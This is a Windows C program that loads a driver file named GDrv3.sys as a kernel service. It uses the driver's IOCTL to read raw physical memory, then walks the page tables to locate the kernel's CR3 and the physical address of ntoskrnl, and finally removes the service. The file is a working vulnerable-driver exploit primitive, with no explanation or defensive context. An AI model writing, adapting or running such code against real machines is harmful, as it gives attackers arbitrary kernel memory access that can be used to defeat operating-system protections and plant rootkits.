#include <windows.h>
#include <winioctl.h>
#include <psapi.h>
#include <stdio.h>
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "advapi32.lib")
#define IOCTL_PR24 CTL_CODE(0xC350, 0x805, METHOD_BUFFERED, FILE_ANY_ACCESS)
static HANDLE g_dev;
static int rp(unsigned long long pa, void* buf, unsigned long sz) {
    struct { unsigned long long a; unsigned long s; unsigned long p; unsigned long long d; } in;
    DWORD r = 0;
    in.a = pa; in.s = sz; in.p = 0; in.d = (unsigned long long)buf;
    return DeviceIoControl(g_dev, IOCTL_PR24, &in, 24, NULL, 0, &r, NULL);
}
int main(void) {
    SC_HANDLE scm, svc; char dir[MAX_PATH]; wchar_t wp[MAX_PATH];
    unsigned long long kbase = 0;
    int nt_idx;
    printf("=== Kernel CR3 finder v2 (no self-ref required) ===\n");
    scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    GetModuleFileNameA(NULL, dir, MAX_PATH);
    { char* s = strrchr(dir,'\\'); if(s) *(s+1)=0; }
    { char p[MAX_PATH]; sprintf_s(p, sizeof(p), "%sGDrv3.sys", dir);
      MultiByteToWideChar(CP_ACP, 0, p, -1, wp, MAX_PATH); }
    svc = CreateServiceW(scm, L"GIOV3", L"GIOV3", SERVICE_ALL_ACCESS,
        SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE, wp, 0,0,0,0,0);
    if (!svc) svc = OpenServiceW(scm, L"GIOV3", SERVICE_ALL_ACCESS);
    StartServiceW(svc, 0, NULL);
    g_dev = CreateFileW(L"\\\\.\\GIOV3", GENERIC_READ|GENERIC_WRITE,
        FILE_SHARE_READ|FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (g_dev == INVALID_HANDLE_VALUE) { printf("[-] no dev\n"); return 1; }
    /* Find ntoskrnl */
    { LPVOID d[1024]; DWORD n; EnumDeviceDrivers(d, sizeof(d), &n);
      for (DWORD i=0; i<n/sizeof(LPVOID); i++) {
          char nm[256]; GetDeviceDriverBaseNameA(d[i], nm, 256);
          if (!_stricmp(nm, "ntoskrnl.exe")) { kbase=(unsigned long long)d[i]; break; }
      }
    }
    nt_idx = (int)((kbase >> 39) & 0x1FF);
    printf("[+] ntoskrnl @ 0x%llX, PML4 idx=%d\n", kbase, nt_idx);
    /* Scan: any page-aligned physical page that has entry[nt_idx] present
     * AND walking the page tables from it reaches ntoskrnl MZ. */
    printf("[*] Scanning physical memory for kernel CR3...\n");
    { unsigned long long pa, found = 0;
      unsigned long long pml4e_raw;
      int candidates = 0;
      for (pa = 0x1000; pa < 0x10000000 && !found; pa += 0x1000) {
          unsigned long long pml4e, pdpte, pde, pte, fpa = 0;
          unsigned short mz = 0;
          /* Read just the one PML4 entry we care about */
          if (!rp(pa + nt_idx * 8, &pml4e_raw, 8)) continue;
          if (!(pml4e_raw & 1)) continue;
          /* Quick filter: the PML4E should point to a reasonable physical address */
          pml4e = pml4e_raw & 0x000FFFFFFFFFF000ULL;
          if (pml4e > 0x800000000ULL) continue; /* >32GB, unlikely real RAM */
          /* Walk to ntoskrnl */
          pdpte = 0;
          if (!rp(pml4e + ((kbase >> 30) & 0x1FF) * 8, &pdpte, 8)) continue;
          if (!(pdpte & 1)) continue;
          if (pdpte & 0x80) {
              fpa = (pdpte & 0x000FFFFFC0000000ULL) + (kbase & 0x3FFFFFFFULL);
          } else {
              unsigned long long pd_base = pdpte & 0x000FFFFFFFFFF000ULL;
              if (pd_base > 0x800000000ULL) continue;
              if (!rp(pd_base + ((kbase >> 21) & 0x1FF) * 8, &pde, 8)) continue;
              if (!(pde & 1)) continue;
              if (pde & 0x80) {
                  fpa = (pde & 0x000FFFFFFFE00000ULL) + (kbase & 0x1FFFFFULL);
              } else {
                  unsigned long long pt_base = pde & 0x000FFFFFFFFFF000ULL;
                  if (pt_base > 0x800000000ULL) continue;
                  if (!rp(pt_base + ((kbase >> 12) & 0x1FF) * 8, &pte, 8)) continue;
                  if (!(pte & 1)) continue;
                  fpa = (pte & 0x000FFFFFFFFFF000ULL) + (kbase & 0xFFFULL);
              }
          }
          if (!fpa || fpa > 0x800000000ULL) continue;
          if (!rp(fpa, &mz, 2)) continue;
          candidates++;
          if (mz == 0x5A4D) {
              found = pa;
              printf("[+] KERNEL CR3 = 0x%llX (checked %d candidates)\n", pa, candidates);
              printf("[+] ntoskrnl PA = 0x%llX, MZ = 0x%04X\n", fpa, mz);
          }
          if (candidates <= 5 && !found) {
              printf("  candidate %d: CR3=0x%llX fpa=0x%llX MZ=0x%04X\n", candidates, pa, fpa, mz);
          }
      }
      if (!found) printf("[-] not found (%d candidates checked)\n", candidates);
    }
    CloseHandle(g_dev);
    { SERVICE_STATUS ss; ControlService(svc, SERVICE_CONTROL_STOP, &ss); }
    DeleteService(svc); CloseServiceHandle(svc); CloseServiceHandle(scm);
    return 0;
}
